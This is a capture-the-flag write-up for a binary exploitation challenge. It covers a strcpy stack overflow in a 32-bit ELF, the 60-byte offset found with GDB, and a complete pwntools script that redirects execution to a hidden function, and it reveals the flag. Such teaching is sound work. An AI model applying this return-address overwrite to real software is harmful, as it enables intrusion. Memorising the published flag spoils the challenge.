# Challenge 5: Eye the Binary

### Description
When you entered the Satellite you found the last running software on the server, that hides within it the last messages that the Captain left for you before being decapitated by the aliens. Your job is to analyze the running software and to work on it to retrieve what the captain has left for you.

### Connection Info
- **Port:** `6500`
- **Connect using Netcat:** `nc <IP_ADDRESS> 6500`
- **Challenge File:** An ELF binary named `override` is provided for analysis.

## Solution

This challenge is a classic binary exploitation (pwn) problem. The goal is to find a vulnerability in the provided `override` program, exploit it to hijack the program's execution flow, and make it run a function that was never supposed to be called - one that prints the flag.

### Step 1: Static Analysis - Understanding the Code

First, we analyze the provided C source code and binary file properties.

#### Code Review (`override.c`)
-   **`main()` function:** The program prompts for an "OVERRIDE KEY" and reads user input into a 128-byte buffer using `gets()`. It then calls `process_key()` with this input.
-   **`process_key(char *user_input)` function:** This is where the critical vulnerability lies.
    -   It declares a local buffer: `char key_buffer[48];`.
    -   It then uses `strcpy(key_buffer, user_input);`. `strcpy` is notoriously unsafe because it does not check the size of the destination buffer. If `user_input` is longer than 47 characters (+1 for the null terminator), it will write past the end of `key_buffer`. This is a classic **buffer overflow**.
-   **`restore_control_systems()` function:** This is a hidden "win" function. It's never called by the main program logic, but it contains the code to open `flag.txt` and print its contents. Our goal is to force the program to execute this function.

#### Binary Analysis
Running `file override` gives us:
```
override: ELF 32-bit LSB executable, ... not stripped
```
Key takeaways:
-   **32-bit ELF:** Addresses are 4 bytes long.
-   **Not Stripped:** This is a huge hint. It means the function names (like `restore_control_systems`) are still in the binary, making it easy to find their addresses.

### Step 2: Finding the Offset to the Return Address

When `process_key` is called, a stack frame is created containing local variables (like `key_buffer`) and the saved return address (EIP). By overflowing `key_buffer`, we can overwrite this return address. We need to find the exact number of bytes to send to start overwriting EIP.

This is typically done with a debugger like GDB and a cyclic pattern.

1.  Generate a unique pattern (e.g., with `pwntools`: `cyclic(100)`).
2.  Run the program in GDB with this pattern as input.
3.  The program will crash with a segmentation fault. The value in the `EIP` register will be a part of our unique pattern (e.g., `0x6161616a`).
4.  We can use `cyclic_find(0x6161616a)` to determine the exact offset.

For this binary, the offset is **60 bytes**. This means we need to send 60 bytes of "junk" data to fill the buffer and reach the location of the saved return address on the stack.

### Step 3: Finding the "Win" Function Address

Since the binary is not stripped, we can easily find the address of our target function, `restore_control_systems`.

Using `objdump` or `gdb`:
```bash
# Using objdump
objdump -t override | grep restore_control_systems

# Or inside GDB
gdb ./override
(gdb) p restore_control_systems
$1 = {<text variable, no debug info>} 0x8049206 <restore_control_systems>
```
The address of our win function is `0x08049206`.

### Step 4: Building the Payload

Our exploit payload will have a simple structure:

`[ 60 bytes of JUNK ] + [ Address of restore_control_systems ]`

-   **JUNK:** 60 'A' characters (`b'A' * 60`) to fill the buffer up to the return address.
-   **New EIP:** The address `0x08049206`. For a 32-bit binary, this must be packed as a 4-byte, little-endian value. `pwntools` handles this with `p32(0x08049206)`.

The final payload is: `b'A' * 60 + p32(0x08049206)`

### Step 5: The Final Exploit Script

The provided `solve.py` script automates this entire process.

```python
from pwn import *

# Connect to the remote server
p = remote("IP_ADDRESS", 6500)

# Offset found using GDB (60 bytes)
offset_to_eip = 60

# Address of the function we want to jump to
win_function_address = 0x08049206

log.info("Building the payload...")

# 1. Fill the buffer with 60 junk bytes ('A')
payload = b'A' * offset_to_eip

# 2. Overwrite the return address with the address of our win function
# p32() packs the address into the correct 4-byte little-endian format.
payload += p32(win_function_address)

log.info(f"Payload: {payload}")

# Wait for the server's prompt
p.recvuntil(b'> ')

# Send the payload
p.sendline(payload)
log.success("Payload sent! Hijacking control flow...")

# Enjoy the flag
p.interactive()
```

When this script is run, it sends the malicious payload. The `strcpy` in the server's code overflows the buffer, and when the `process_key` function attempts to return, it pops our crafted address (`0x08049206`) into the EIP register. The program's execution is diverted to `restore_control_systems`, which then prints the flag.

### The Flag
**Flag:** `THE_ROBOT_MONKEY_LISTENS`